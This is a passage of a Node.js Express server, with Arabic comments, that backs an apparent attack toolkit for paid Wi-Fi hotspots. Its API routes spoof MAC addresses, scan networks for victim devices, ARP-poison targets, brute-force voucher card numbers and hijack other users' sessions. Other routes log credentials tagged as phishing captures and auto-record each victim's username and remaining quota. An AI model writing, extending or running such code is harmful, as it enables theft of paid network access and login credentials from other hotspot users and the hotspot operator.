const express = require('express');
const path = require('path');
const { execFile, exec } = require('child_process');
const logger = require('./utils/logger');
const wifiManager = require('./core/wifi-manager');
const hotspotAuth = require('./core/hotspot-auth');

if (process.platform === 'win32') {
  execFile('powershell', ['-NoProfile', '-ExecutionPolicy', 'Bypass', '-File', path.join(__dirname, '..', 'scripts', 'disable-quickedit.ps1')], { timeout: 5000 }, () => {});
}
process.on('uncaughtException', err => logger.error('UNCAUGHT', err.message));
process.on('unhandledRejection', err => logger.error('UNHANDLED', err && err.message || err));

const proxyServer = require('./core/proxy-server');
const quotaMonitor = require('./core/quota-monitor');
const cardRotator = require('./core/card-rotator');
const sessionStore = require('./core/session-store');
const networkScanner = require('./core/network-scanner');
const deepScanner = require('./core/deep-scanner');
const filterDuplicateOui = deepScanner.filterDuplicateOui;
const arpSpoofer = require('./core/arp-spoofer');
const cardBruteForce = require('./core/card-bruteforce');
const sessionHijack = require('./core/session-hijack');
const credentialCapture = require('./core/credential-capture');
const favoriteStore = require('./core/favorite-store');
const sessionDetector = require('./core/session-detector');
const scanHistoryStore = require('./core/scan-history');
const adapterStore = require('./core/adapter-store');
const config = require('../config/default.json');

// ===== الموديولات الجديدة لإدارة الهوية الكاملة =====
const ipMacTracker = require('./core/ip-mac-tracker');
const windowsIpManager = require('./core/windows-ip-manager');
const identityHijackManager = require('./core/identity-hijack-manager');

const app = express();
const PORT = config.server.port || 3003;
const HOST = config.server.host || '0.0.0.0';
const PROXY_PORT = config.proxy.port || 8080;

app.use(express.json());
app.use(express.static(path.join(__dirname, '..', 'public')));

app.use((req, res, next) => {
  logger.debug(`${req.method} ${req.path}`);
  next();
});

function apiResponse(res, result) {
  res.status(result.statusCode || 200).json(result);
}

app.get('/api/status', (req, res) => {
  apiResponse(res, {
    isSuccess: true,
    value: {
      cardRotator: cardRotator.getState(),
      proxy: { running: proxyServer.isRunning(), bytes: proxyServer.getBytesTransferred() },
      session: hotspotAuth.getActiveSession(),
      cards: sessionStore.getStats(),
    },
    error: null,
    statusCode: 200,
  });
});

app.get('/api/wifi', async (req, res) => {
  try {
    const info = await wifiManager.getAdapterInfo();
    apiResponse(res, { isSuccess: true, value: info, error: null, statusCode: 200 });
  } catch (err) {
    apiResponse(res, { isSuccess: false, value: null, error: err.message, statusCode: 500 });
  }
});

// قائمة كروت الشبكة اللاسلكية المتوفرة + الكرت المختار
app.get('/api/wifi/adapters', async (req, res) => {
  try {
    const adapters = await adapterStore.listAdapters();
    apiResponse(res, {
      isSuccess: true,
      value: { adapters, selected: adapterStore.getSelected() },
      error: null,
      statusCode: 200,
    });
  } catch (err) {
    apiResponse(res, { isSuccess: false, value: null, error: err.message, statusCode: 500 });
  }
});

// اختيار كرت الشبكة الفعّال (تُوسم به كل البيانات)
app.post('/api/adapters/select', (req, res) => {
  const { name, description, macAddress, permanentAddress, ipAddress, gateway, ssid, interfaceIndex } = req.body || {};
  const result = adapterStore.setSelected({ name, description, macAddress, permanentAddress, ipAddress, gateway, ssid, interfaceIndex });
  apiResponse(res, result);
});

app.get('/api/adapters/selected', (req, res) => {
  apiResponse(res, { isSuccess: true, value: adapterStore.getSelected(), error: null, statusCode: 200 });
});

// ملخّص المحاولات السابقة لتغيير MAC على الكرت المختار
app.get('/api/adapters/attempt', (req, res) => {
  const mac = req.query.mac || '';
  const adapterName = req.query.adapter || undefined;
  apiResponse(res, { isSuccess: true, value: adapterStore.getPriorAttempt(mac, adapterName), error: null, statusCode: 200 });
});

app.delete('/api/adapters/attempts', (req, res) => {
  adapterStore.clearAttempts();
  apiResponse(res, { isSuccess: true, value: { cleared: true }, error: null, statusCode: 200 });
});

app.post('/api/wifi/spoof', async (req, res) => {
  try {
    const mac = req.body.mac || null;
    const result = await wifiManager.spoofMac(mac);
    apiResponse(res, { isSuccess: true, value: result, error: null, statusCode: 200 });
  } catch (err) {
    apiResponse(res, { isSuccess: false, value: null, error: err.message, statusCode: 500 });
  }
});

app.post('/api/wifi/reset', async (req, res) => {
  try {
    const result = await wifiManager.resetMac();
    apiResponse(res, { isSuccess: true, value: result, error: null, statusCode: 200 });
  } catch (err) {
    apiResponse(res, { isSuccess: false, value: null, error: err.message, statusCode: 500 });
  }
});

app.get('/api/hotspot/login', async (req, res) => {
  const { username, domain } = req.query;
  if (!username) {
    apiResponse(res, { isSuccess: false, value: null, error: 'username required', statusCode: 400 });
    return;
  }
  const result = await hotspotAuth.login(username, domain);
  apiResponse(res, result);
});

app.get('/api/hotspot/logout', async (req, res) => {
  const result = await hotspotAuth.logout();
  apiResponse(res, result);
});

app.get('/api/hotspot/status', async (req, res) => {
  const result = await hotspotAuth.getRemainingQuota();
  apiResponse(res, result);
});

app.get('/api/hotspot/config', (req, res) => {
  apiResponse(res, {
    isSuccess: true,
    value: hotspotAuth.getConfig(),
    error: null,
    statusCode: 200,
  });
});

app.put('/api/hotspot/config', (req, res) => {
  const updates = req.body;
  if (!updates || Object.keys(updates).length === 0) {
    apiResponse(res, { isSuccess: false, value: null, error: 'No updates provided', statusCode: 400 });
    return;
  }
  hotspotAuth.updateConfig(updates);
  apiResponse(res, {
    isSuccess: true,
    value: hotspotAuth.getConfig(),
    error: null,
    statusCode: 200,
  });
});

app.post('/api/hotspot/test-login', async (req, res) => {
  const { card, domain, ...testConfig } = req.body;
  if (!card) {
    apiResponse(res, { isSuccess: false, value: null, error: 'card number required', statusCode: 400 });
    return;
  }
  const result = await hotspotAuth.testLogin(card, domain, Object.keys(testConfig).length ? testConfig : null);
  apiResponse(res, result);
});

app.get('/api/cards', (req, res) => {
  const cards = sessionStore.getCards();
  const stats = sessionStore.getStats();
  apiResponse(res, { isSuccess: true, value: { cards, stats }, error: null, statusCode: 200 });
});

app.post('/api/cards', (req, res) => {
  const { number, domain, profile, password } = req.body;
  if (!number) {
    apiResponse(res, { isSuccess: false, value: null, error: 'Card number required', statusCode: 400 });
    return;
  }
  const result = sessionStore.addCard({ number, domain, profile, password });
  apiResponse(res, result);
});

app.put('/api/cards/:index', (req, res) => {
  const index = parseInt(req.params.index, 10);
  const result = sessionStore.updateCard(index, req.body);
  apiResponse(res, result);
});

app.delete('/api/cards/:index', (req, res) => {
  const index = parseInt(req.params.index, 10);
  const result = sessionStore.removeCard(index);
  apiResponse(res, result);
});

app.get('/api/rotation/start', async (req, res) => {
  const result = await cardRotator.start();
  apiResponse(res, result);
});

app.get('/api/rotation/stop', (req, res) => {
  const result = cardRotator.stop();
  apiResponse(res, result);
});

app.get('/api/rotation/state', (req, res) => {
  apiResponse(res, {
    isSuccess: true,
    value: cardRotator.getState(),
    error: null,
    statusCode: 200,
  });
});

app.get('/api/history', (req, res) => {
  const limit = parseInt(req.query.limit, 10) || 50;
  apiResponse(res, {
    isSuccess: true,
    value: sessionStore.getHistory(limit),
    error: null,
    statusCode: 200,
  });
});

app.get('/api/scan-history', (req, res) => {
  const limit = parseInt(req.query.limit, 10) || 20;
  apiResponse(res, {
    isSuccess: true,
    value: {
      scans: scanHistoryStore.getScans(limit),
      knownDevices: scanHistoryStore.getKnownDevices(),
      totalKnown: scanHistoryStore.getKnownDevicesCount(),
    },
    error: null,
    statusCode: 200,
  });
});

app.get('/api/scan-history/grouped', (req, res) => {
  const { sortBy, sortDir, adapter } = req.query;
  apiResponse(res, {
    isSuccess: true,
    value: scanHistoryStore.getGroupedByNetwork(sortBy, sortDir, adapter || null),
    error: null,
    statusCode: 200,
  });
});

app.post('/api/mac-devices/hijack', (req, res) => {
  const { mac } = req.body;
  if (!mac) return apiResponse(res, { isSuccess: false, value: null, error: 'MAC required', statusCode: 400 });
  apiResponse(res, { isSuccess: true, value: scanHistoryStore.recordHijackForMac(mac), error: null, statusCode: 200 });
});

app.post('/api/mac-devices/favorite', (req, res) => {
  const { mac } = req.body;
  if (!mac) return apiResponse(res, { isSuccess: false, value: null, error: 'MAC required', statusCode: 400 });
  apiResponse(res, { isSuccess: true, value: scanHistoryStore.toggleFavorite(mac), error: null, statusCode: 200 });
});

app.get('/api/scan-history/devices', (req, res) => {
  apiResponse(res, {
    isSuccess: true,
    value: scanHistoryStore.getKnownDevices(),
    error: null,
    statusCode: 200,
  });
});

app.get('/api/scan-history/:id', (req, res) => {
  const id = parseInt(req.params.id, 10);
  const detail = scanHistoryStore.getScanDetail(id);
  if (!detail) {
    apiResponse(res, { isSuccess: false, value: null, error: 'Scan not found', statusCode: 404 });
    return;
  }
  apiResponse(res, { isSuccess: true, value: detail, error: null, statusCode: 200 });
});

app.delete('/api/scan-history', (req, res) => {
  scanHistoryStore.clear();
  apiResponse(res, { isSuccess: true, value: { cleared: true }, error: null, statusCode: 200 });
});

app.get('/api/network/scan', async (req, res) => {
  try {
    const subnet = req.query.subnet || null;
    const timeout = parseInt(req.query.timeout, 10) || 150;
    const result = await networkScanner.scan(subnet, timeout);
    apiResponse(res, result);
  } catch (err) {
    apiResponse(res, { isSuccess: false, value: null, error: err.message, statusCode: 500 });
  }
});

app.get('/api/network/gateway', async (req, res) => {
  try {
    const result = await networkScanner.scanGateway();
    apiResponse(res, result);
  } catch (err) {
    apiResponse(res, { isSuccess: false, value: null, error: err.message, statusCode: 500 });
  }
});

app.get('/api/network/scan-deep', async (req, res) => {
  try {
    const subnet = req.query.subnet || null;
    const timeout = parseInt(req.query.timeout, 10) || 150;
    const subnetStart = parseInt(req.query.subnetStart, 10);
    const subnetEnd = parseInt(req.query.subnetEnd, 10);
    const result = await deepScanner.scan(subnet, timeout, isNaN(subnetStart) ? -1 : subnetStart, isNaN(subnetEnd) ? -1 : subnetEnd);
    apiResponse(res, result);
  } catch (err) {
    apiResponse(res, { isSuccess: false, value: null, error: err.message, statusCode: 500 });
  }
});

app.get('/api/network/enhanced-scan', async (req, res) => {
  try {
    const subnet = req.query.subnet || null;
    const timeout = parseInt(req.query.timeout, 10) || 150;
    const result = await networkScanner.enhancedScan(subnet, timeout);
    scanHistoryStore.recordScan(result);
    apiResponse(res, result);
  } catch (err) {
    apiResponse(res, { isSuccess: false, value: null, error: err.message, statusCode: 500 });
  }
});

app.get('/api/network/scan-fallback', async (req, res) => {
  try {
    const subnet = req.query.subnet || null;
    const timeout = parseInt(req.query.timeout, 10) || 150;
    const result = await networkScanner.scanFallback(subnet, timeout);
    apiResponse(res, result);
  } catch (err) {
    apiResponse(res, { isSuccess: false, value: null, error: err.message, statusCode: 500 });
  }
});

app.get('/api/network/deep-enhanced', async (req, res) => {
  let done = false;
  logger.info(`[REQ] ${req.method} /api/network/deep-enhanced`);
  const timer = setTimeout(() => {
    if (!done) { done = true; logger.error(`[REQ] ❌ deep-enhanced انتهت المهلة (300s)`); apiResponse(res, { isSuccess: false, value: null, error: 'انتهت مهلة المسح العميق (5 دقائق)', statusCode: 504 }); }
  }, 300000);
  try {
    const subnet = req.query.subnet || null;
    const timeout = parseInt(req.query.timeout, 10) || 50;
    const subnetStart = parseInt(req.query.subnetStart, 10);
    const subnetEnd = parseInt(req.query.subnetEnd, 10);
    const result = await deepScanner.enhancedScan(subnet, timeout, isNaN(subnetStart) ? -1 : subnetStart, isNaN(subnetEnd) ? -1 : subnetEnd);
    clearTimeout(timer);
    if (!done) { done = true; filterDuplicateOui(result); logger.info(`[REQ] ✅ deep-enhanced: success=${result.isSuccess} total=${result.value ? result.value.totalFound : 0} source=${result.value ? result.value.source : '?'}`); scanHistoryStore.recordScan(result); apiResponse(res, result); }
  } catch (err) {
    clearTimeout(timer);
    if (!done) { done = true; logger.error(`[REQ] ❌ deep-enhanced خطأ: ${err.message}`); apiResponse(res, { isSuccess: false, value: null, error: err.message, statusCode: 500 }); }
  }
});

app.get('/api/network/probe-real', async (req, res) => {
  let done = false;
  logger.info(`[REQ] ${req.method} /api/network/probe-real`);
  const timer = setTimeout(() => {
    if (!done) { done = true; logger.error(`[REQ] ❌ probe-real انتهت المهلة (300s)`); apiResponse(res, { isSuccess: false, value: null, error: 'انتهت مهلة المسح اليقيني', statusCode: 504 }); }
  }, 300000);
  try {
    const subnet = req.query.subnet || null;
    const result = await deepScanner.probeRealDevices(subnet);
    clearTimeout(timer);
    if (!done) {
      done = true;
      filterDuplicateOui(result);
      if (result.isSuccess && result.value && result.value.hosts) {
        let hosts = result.value.hosts;

        hosts.forEach(h => {
          if (h.mac && h.mac !== 'N/A') h.isFavorite = favoriteStore.isFavorite(h.mac);
          const known = h.mac === 'N/A' && favoriteStore.findByIp(h.ip);
          if (known) {
            h.mac = known.mac;
            try { h.vendor = networkScanner.lookupVendor(known.mac); } catch(e){}
            h.hasUniqueMac = true;
            h.isFavorite = true;
            h.isConfirmed = true;
            h.confirmation = (h.confirmation || []).concat('favorite');
          }
        });

                // Append any favorite (known) device whose IP was not discovered during
        // the scan, so saved phones/clients always appear in results.
        try {
          const knownFavs = (favoriteStore.getWithIp ? favoriteStore.getWithIp() : []);
          for (const f of knownFavs) {
            if (!f.ip || hosts.find(h => h.ip === f.ip)) continue;
            const mac = f.mac || 'N/A';
            const prefix = f.ip.split('.').slice(0, 3).join('.');
            const _gwPrefix = (result.value.gateway || '').split('.').slice(0, 3).join('.');
            hosts.push({
              ip: f.ip, mac, openPorts: '', portCount: 0,
              deviceType: 'Client Device', vendor: (mac !== 'N/A' ? (networkScanner.lookupVendor ? networkScanner.lookupVendor(mac) : 'Unknown') : 'Unknown'),
              isGateway: false, subnet: prefix, hasUniqueMac: mac !== 'N/A',
              source: 'favorite',
              confirmation: ['favorite'],
              networkTag: `${prefix}.x`,
              isSameSubnetAsGateway: !!(prefix && prefix === _gwPrefix),
              isFavorite: true, isConfirmed: true,
            });
          }
        } catch (e) {}

        // Do not restrict results to the adapter's own /24: hotspot pools span
        // multiple /24 subnets (e.g. 172.21.14-37), so filtering here would
        // hide devices on adjacent subnets (including the user's phone).
        let wifiIp = '';
        try { const info = await wifiManager.getAdapterInfo(); wifiIp = info.ipAddress || ''; } catch {}
        // (wifiIp retained for logging only)
        hosts.sort((a, b) => {
          if (a.isFavorite !== b.isFavorite) return a.isFavorite ? -1 : 1;
          // البوابة تظهر دائماً في الأعلى (بعد المفضلة) حتى لو كان MAC محجوباً
          if (a.isGateway !== b.isGateway) return a.isGateway ? -1 : 1;
          if (a.hasUniqueMac !== b.hasUniqueMac) return a.hasUniqueMac ? -1 : 1;
          const order = { 'gateway': 0, 'router-api': 1, 'tcp-connect': 2, 'arp-unique-mac': 3, 'neighbor-table': 4, 'arp-after-sweep': 5, 'icmp-reply': 6, 'arp-proxy': 7, 'favorite': 8 };
          const aC = a.confirmation ? a.confirmation[0] : '';
          const bC = b.confirmation ? b.confirmation[0] : '';
          return (order[aC] || 9) - (order[bC] || 9);
        });
        result.value.hosts = hosts;
        result.value.totalFound = hosts.length;
        result.value.confirmedCount = hosts.filter(h => h.isConfirmed).length;
        result.value.sameSubnetCount = hosts.filter(h => h.isSameSubnetAsGateway).length;
      }
      if (result.isSuccess && result.value && !result.value.ssid) {
        result.value.ssid = '-';
      }
      logger.info(`[REQ] ✅ probe-real: success=${result.isSuccess} total=${result.value ? result.value.totalFound : 0}`);
      scanHistoryStore.recordScan(result);
      apiResponse(res, result);
    }
  } catch (err) {
    clearTimeout(timer);
    if (!done) { done = true; logger.error(`[REQ] ❌ probe-real خطأ: ${err.message}`); apiResponse(res, { isSuccess: false, value: null, error: err.message, statusCode: 500 }); }
  }
});

app.get('/api/network/arp-only', async (req, res) => {
  logger.info(`[REQ] ${req.method} /api/network/arp-only`);
  try {
    const result = await deepScanner.arpOnly();
    filterDuplicateOui(result);
    logger.info(`[REQ] ✅ arp-only: success=${result.isSuccess} total=${result.value ? result.value.totalFound : 0}`);
    scanHistoryStore.recordScan(result);
    apiResponse(res, result);
  } catch (err) {
    logger.error(`[REQ] ❌ arp-only خطأ: ${err.message}`);
    apiResponse(res, { isSuccess: false, value: null, error: err.message, statusCode: 500 });
  }
});

app.get('/api/network/arp-simple', async (req, res) => {
  logger.info(`[REQ] ${req.method} /api/network/arp-simple`);
  try {
    const hosts = [], seen = new Set();
    const stdout = await new Promise((resolve, reject) => {
      exec('arp -a', { timeout: 7000, maxBuffer: 1024 * 1024 }, (err, stdout) => {
        if (err && !stdout) { reject(err); return; }
        resolve(stdout || '');
      });
    });
    for (const line of stdout.split('\n')) {
      const m = line.match(/(\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3})\s+([0-9A-Fa-f]{2}[-:][0-9A-Fa-f]{2}[-:][0-9A-Fa-f]{2}[-:][0-9A-Fa-f]{2}[-:][0-9A-Fa-f]{2}[-:][0-9A-Fa-f]{2})/);
      if (m && !seen.has(m[1])) {
        seen.add(m[1]);
        const ip = m[1], mac = m[2].toUpperCase().replace(/-/g, ':');
        if (mac !== '00:00:00:00:00:00' && !mac.startsWith('01:00:5E') && mac !== 'FF:FF:FF:FF:FF:FF') {
          hosts.push({ ip, mac });
        }
      }
    }
    hosts.sort((a, b) => a.ip.localeCompare(b.ip, undefined, { numeric: true }));
    const arpSimpleResult = { isSuccess: true, value: { hosts, totalFound: hosts.length, source: 'arp-simple' }, error: null, statusCode: 200 };
    filterDuplicateOui(arpSimpleResult);
    res.json(arpSimpleResult);
  } catch (err) {
    logger.error(`[REQ] ❌ arp-simple خطأ: ${err.message}`);
    apiResponse(res, { isSuccess: false, value: null, error: err.message, statusCode: 500 });
  }
});

app.get('/api/network/arp-ping', async (req, res) => {
  logger.info(`[REQ] ${req.method} /api/network/arp-ping`);
  try {
    const ips = [];
    for (let octet of ['0', '1', '3']) {
      for (let i = 1; i <= 254; i++) ips.push(`172.0.${octet}.${i}`);
    }
    const pingBatch = (list) => Promise.all(list.map(ip => new Promise(r => {
      execFile('ping', ['-n', '1', '-w', '50', ip], { timeout: 300 }, () => r(ip));
    })));
    const batchResults = [];
    for (let i = 0; i < ips.length; i += 100) {
      batchResults.push(...await pingBatch(ips.slice(i, i + 100)));
    }
    await new Promise(resolve => setTimeout(resolve, 1500));
    const stdout = await new Promise((resolve, reject) => {
      exec('arp -a', { timeout: 7000, maxBuffer: 1024 * 1024 }, (err, stdout) => {
        if (err && !stdout) { reject(err); return; }
        resolve(stdout || '');
      });
    });
    const arpMap = {};
    for (const line of stdout.split('\n')) {
      const m = line.match(/(\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3})\s+([0-9A-Fa-f]{2}[-:][0-9A-Fa-f]{2}[-:][0-9A-Fa-f]{2}[-:][0-9A-Fa-f]{2}[-:][0-9A-Fa-f]{2}[-:][0-9A-Fa-f]{2})/);
      if (m) arpMap[m[1]] = m[2].toUpperCase().replace(/-/g, ':');
    }
    const routerMac = arpMap['172.0.0.1'] || '';
    const hosts = batchResults.filter(ip => {
      const mac = arpMap[ip] || '';
      return mac && mac !== '00:00:00:00:00:00' && !mac.startsWith('01:00:5E') && mac !== 'FF:FF:FF:FF:FF:FF';
    }).map(ip => ({
      ip, mac: arpMap[ip] || '',
      isConfirmed: arpMap[ip] && arpMap[ip] !== routerMac,
    }));
    hosts.sort((a, b) => a.ip.localeCompare(b.ip, undefined, { numeric: true }));
    const arpPingResult = { isSuccess: true, value: { hosts, totalFound: hosts.length, source: 'arp-ping' }, error: null, statusCode: 200 };
    filterDuplicateOui(arpPingResult);
    res.json(arpPingResult);
  } catch (err) {
    logger.error(`[REQ] ❌ arp-ping خطأ: ${err.message}`);
    apiResponse(res, { isSuccess: false, value: null, error: err.message, statusCode: 500 });
  }
});

app.post('/api/network/router-api/configure', async (req, res) => {
  const { host, username, password, port, useHttps } = req.body;
  if (!host) {
    apiResponse(res, { isSuccess: false, value: null, error: 'Router host IP required', statusCode: 400 });
    return;
  }
  const result = await networkScanner.configureRouterApi(host, username, password, port, useHttps);
  apiResponse(res, result);
});

app.get('/api/network/router-api/config', async (req, res) => {
  const cfg = config.router || {};
  apiResponse(res, {
    isSuccess: true,
    value: { host: cfg.host || '', port: cfg.port || 443, username: cfg.username || 'admin', useHttps: cfg.useSsl !== false },
    error: null,
    statusCode: 200,
  });
});

app.get('/api/network/router-api/test', async (req, res) => {
  try {
    const api = networkScanner.getMikrotikApi();
    if (!api.enabled) {
      apiResponse(res, { isSuccess: false, value: null, error: 'Router API not configured', statusCode: 400 });
      return;
    }
    const leases = await api.getDhcpLeases();
    const arp = await api.getArpTable();
    const hotspot = await api.getActiveHotspotSessions();
    apiResponse(res, {
      isSuccess: true,
      value: {
        success: true,
        identity: api.host || '',
        version: leases.length > 0 ? 'DHCP: ' + leases.length + ' leases' : 'connected',
        leaseCount: leases.length,
        arpCount: arp.length,
        hotspotCount: hotspot.length,
      },
      error: null,
      statusCode: 200,
    });
  } catch (err) {
    apiResponse(res, { isSuccess: false, value: { success: false, error: err.message }, error: null, statusCode: 200 });
  }
});

app.get('/api/network/hotspot-check', async (req, res) => {
  const result = await deepScanner.checkHotspot();
  apiResponse(res, result);
});

app.get('/api/arp/table', async (req, res) => {
  const result = await arpSpoofer.getArpTable();
  apiResponse(res, result);
});

app.post('/api/arp/poison', async (req, res) => {
  const { targetIp, targetMac, durationSeconds } = req.body;
  if (!targetIp || !targetMac) {
    apiResponse(res, { isSuccess: false, value: null, error: 'targetIp and targetMac required', statusCode: 400 });
    return;
  }
  const result = await arpSpoofer.poisonTarget(targetIp, targetMac, durationSeconds || 30);
  apiResponse(res, result);
});

app.get('/api/arp/stop', (req, res) => {
  const result = arpSpoofer.stopPoison();
  apiResponse(res, result);
});

app.get('/api/arp/status', (req, res) => {
  apiResponse(res, {
    isSuccess: true, value: arpSpoofer.getStatus(), error: null, statusCode: 200,
  });
});

app.get('/api/bruteforce/start', (req, res) => {
  const prefix = req.query.prefix || '262277';
  const rangeStart = parseInt(req.query.start, 10) || 0;
  const rangeEnd = parseInt(req.query.end, 10) || 9999;
  const result = cardBruteForce.start({ prefix, rangeStart, rangeEnd });
  apiResponse(res, result);
});

app.get('/api/bruteforce/pause', (req, res) => {
  apiResponse(res, cardBruteForce.pause());
});

app.get('/api/bruteforce/resume', (req, res) => {
  apiResponse(res, cardBruteForce.resume());
});

app.get('/api/bruteforce/stop', (req, res) => {
  apiResponse(res, cardBruteForce.stop());
});

app.get('/api/bruteforce/state', (req, res) => {
  apiResponse(res, {
    isSuccess: true, value: cardBruteForce.getState(), error: null, statusCode: 200,
  });
});

app.post('/api/hijack', async (req, res) => {
  const { targetIp, targetMac, mode, strategy } = req.body;
  if (!targetIp || !targetMac) {
    apiResponse(res, { isSuccess: false, value: null, error: 'targetIp and targetMac required', statusCode: 400 });
    return;
  }
  const apiMac = (targetMac || '').toUpperCase().replace(/-/g, ':');
  const blockedMac = (config.hijack?.blockedGatewayMac || 'DC:2C:6E:31:06:A2').toUpperCase();
  if (apiMac === blockedMac) {
    apiResponse(res, { isSuccess: false, value: null, error: 'لا يمكن اختراق البوابة (MAC الراوتر) — اختر جهاز عميل', statusCode: 400 });
    return;
  }
  try {
    const hijackOptions = { strategy: strategy || 'session-capture', ssid: req.body.ssid || '' };
    if (req.body.forceIp) {
      hijackOptions.forceIp = req.body.forceIp;
      hijackOptions.forceGateway = req.body.forceGateway || '';
    }
    const result = mode === 'full'
      ? await sessionHijack.fullHijack(targetIp, targetMac, hijackOptions)
      : await sessionHijack.quickHijack(targetIp, targetMac, hijackOptions);
    apiResponse(res, result);
  } catch (err) {
    logger.error('Hijack route crashed', err.message);
    apiResponse(res, { isSuccess: false, value: null, error: err.message, statusCode: 500 });
  }
});

app.post('/api/hijack/check', async (req, res) => {
  const { targetIp, targetMac } = req.body;
  if (!targetIp || !targetMac) {
    apiResponse(res, { isSuccess: false, value: null, error: 'targetIp and targetMac required', statusCode: 400 });
    return;
  }
  const result = await sessionHijack.checkTarget(targetIp, targetMac);
  apiResponse(res, result);
});

app.post('/api/hijack/analyze', async (req, res) => {
  const { targetIp, targetMac } = req.body;
  if (!targetIp) {
    apiResponse(res, { isSuccess: false, value: null, error: 'targetIp required', statusCode: 400 });
    return;
  }
  try {
    let gatewayIp = null;
    try {
      const { execFileSync } = require('child_process');
      const ipOut = execFileSync('powershell.exe', [
        '-NoProfile', '-Command',
        '$r=Get-NetRoute -DestinationPrefix "0.0.0.0/0"|Where-Object NextHop -ne "0.0.0.0"|Select-Object -First 1; if($r){$r.NextHop}else{$null}'
      ], { timeout: 3000, encoding: 'utf-8' });
      gatewayIp = (ipOut || '').trim();
    } catch {}
    const result = await sessionHijack.analyzeTarget(targetIp, targetMac, gatewayIp);
    apiResponse(res, { isSuccess: true, value: result, error: null, statusCode: 200 });
  } catch (err) {
    apiResponse(res, { isSuccess: false, value: null, error: err.message, statusCode: 500 });
  }
});

app.get('/api/hijack/verify', async (req, res) => {
  const result = await sessionHijack.verifyCurrentSession();
  apiResponse(res, result);
});

app.get('/api/hijack/state', (req, res) => {
  apiResponse(res, {
    isSuccess: true, value: sessionHijack.getState(), error: null, statusCode: 200,
  });
});

app.get('/api/hijack/strategies', (req, res) => {
  apiResponse(res, {
    isSuccess: true, value: sessionHijack.getStrategies(), error: null, statusCode: 200,
  });
});

function sseWrite(res, data) {
  try {
    const payload = `data: ${JSON.stringify(data)}\n\n`;
    res.write(payload);
  } catch (err) {
    logger.warn('SSE write failed (client disconnected)', err.message);
  }
}

app.get('/api/hijack/progress', (req, res) => {
  res.writeHead(200, {
    'Content-Type': 'text/event-stream',
    'Cache-Control': 'no-cache',
    'Connection': 'keep-alive',
    'Access-Control-Allow-Origin': '*',
  });

  const current = sessionHijack.getCurrentProgress();
  if (current) {
    sseWrite(res, { type: 'progress', data: current });
  }

  const onStep = (event) => {
    sseWrite(res, { type: 'step', data: event });
  };
  const onLog = (event) => {
    sseWrite(res, { type: 'log', data: event });
  };
  const onProgress = (progress) => {
    sseWrite(res, { type: 'progress', data: progress });
  };

  const emitter = sessionHijack.getProgressEmitter();
  emitter.on('hijack-step', onStep);
  emitter.on('hijack-log', onLog);
  emitter.on('hijack-progress', onProgress);

  const keepAlive = setInterval(() => {
    try { res.write(`:keepalive\n\n`); } catch {}
  }, 10000);

  req.on('close', () => {
    clearInterval(keepAlive);
    emitter.off('hijack-step', onStep);
    emitter.off('hijack-log', onLog);
    emitter.off('hijack-progress', onProgress);
  });
});

app.post('/api/session/detect', async (req, res) => {
  const { devices, maxDevices } = req.body;
  if (!devices || !Array.isArray(devices) || devices.length === 0) {
    apiResponse(res, { isSuccess: false, value: null, error: 'devices array required', statusCode: 400 });
    return;
  }
  const result = await sessionDetector.detectSessions(devices, { maxDevices });
  apiResponse(res, result);
});

app.get('/api/session/detect/progress', (req, res) => {
  res.writeHead(200, {
    'Content-Type': 'text/event-stream',
    'Cache-Control': 'no-cache',
    'Connection': 'keep-alive',
    'Access-Control-Allow-Origin': '*',
  });

  const lastResult = sessionDetector.getLastResult();
  if (lastResult) {
    sseWrite(res, { type: 'result', data: lastResult });
  }

  const onEvent = (event) => {
    sseWrite(res, { type: 'event', data: event });
  };

  const emitter = sessionDetector.getProgressEmitter();
  emitter.on('session-detect', onEvent);

  const keepAlive = setInterval(() => {
    try { res.write(`:keepalive\n\n`); } catch {}
  }, 10000);

  req.on('close', () => {
    clearInterval(keepAlive);
    emitter.off('session-detect', onEvent);
  });
});

app.get('/api/session/detect/result', (req, res) => {
  apiResponse(res, {
    isSuccess: true,
    value: sessionDetector.getLastResult(),
    error: null,
    statusCode: 200,
  });
});

app.post('/api/session/detect/cancel', (req, res) => {
  sessionDetector.cancel();
  apiResponse(res, {
    isSuccess: true,
    value: { cancelled: true },
    error: null,
    statusCode: 200,
  });
});

app.post('/api/capture/submit', async (req, res) => {
  const { username, domain, password, source, ipAddress, userAgent, forwardToLogin, hotspotUrl } = req.body;
  if (!username) {
    apiResponse(res, { isSuccess: false, value: null, error: 'username required', statusCode: 400 });
    return;
  }
  let forwarded = false;
  if (forwardToLogin && hotspotUrl) {
    try {
      const axios = require('axios');
      const loginUrl = hotspotUrl.replace(/\/+$/, '') + '/login';
      const params = new URLSearchParams();
      params.set('username', username);
      if (password) params.set('password', password);
      if (domain) params.set('domain', domain);
      await axios.get(`${loginUrl}?${params.toString()}`, { timeout: 5000, validateStatus: () => true });
      forwarded = true;
    } catch {}
  }
  const result = credentialCapture.addCredential(username, { domain, password, source: source || 'phishing', ipAddress: ipAddress || '', userAgent: userAgent || '', forwardedToLogin: forwarded, hotspotUrl: hotspotUrl || '' });
  apiResponse(res, result);
});

app.get('/api/capture/check', async (req, res) => {
  const cfg = hotspotAuth.getConfig();
  const hotspotUrl = req.query.url || cfg.url || '';
  const statusPath = req.query.status || cfg.statusEndpoint || '/status';
  const result = await credentialCapture.fetchLastuser(hotspotUrl, statusPath);
  if (result.isSuccess && result.value && result.value.lastuser) {
    // ربط lastuser بالعنوان الذي رآه الهوتسبوت: إن لم يُمرَّر صراحةً نستخدم
    // عنوان الكرت الحالي (بعد الانتحال يصبح هو عنوان الهدف نفسه).
    let victimMac = credentialCapture.normalizeMac(req.query.mac || '');
    let victimIp = req.query.ip || '';
    let ssid = req.query.ssid || '';
    if (!victimMac) {
      try {
        const quick = await wifiManager.quickCheck();
        victimMac = credentialCapture.normalizeMac((quick && quick.macAddress) || '');
        if (!ssid) ssid = (quick && quick.ssid) || '';
      } catch {}
    }
    credentialCapture.addCredential(result.value.lastuser, { source: 'auto-detect', victimMac, victimIp, ssid, hotspotUrl: hotspotUrl || result.value.url || 'auto', remainingBytes: result.value.bytes != null ? parseInt(result.value.bytes, 10) : null, remainingTime: result.value.time != null ? parseInt(result.value.time, 10) : null });
    result.value.autoCaptured = true;
    result.value.victimMac = victimMac;
  }
  apiResponse(res, result);
});

app.get('/api/capture/credentials', (req, res) => {
  const limit = parseInt(req.query.limit, 10) || 100;
  const stats = credentialCapture.getStats();
  apiResponse(res, {
    isSuccess: true,
    value: { credentials: credentialCapture.getCredentials(limit), stats },
    error: null,
